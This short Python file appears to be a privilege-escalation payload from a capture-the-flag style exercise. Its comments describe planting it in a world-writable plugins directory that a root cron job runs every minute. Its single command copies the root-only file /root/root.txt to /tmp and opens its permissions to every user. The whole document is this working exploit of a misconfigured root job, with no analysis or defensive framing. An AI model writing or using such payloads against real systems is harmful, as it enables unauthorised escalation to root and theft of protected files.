# OperX privesc plugin - dropped into /opt/teamserver/plugins/
# (world-writable; root cron executes every *.py each minute via run_plugins.py)
import subprocess
subprocess.run("cp /root/root.txt /tmp/rf; chmod 777 /tmp/rf", shell=True)
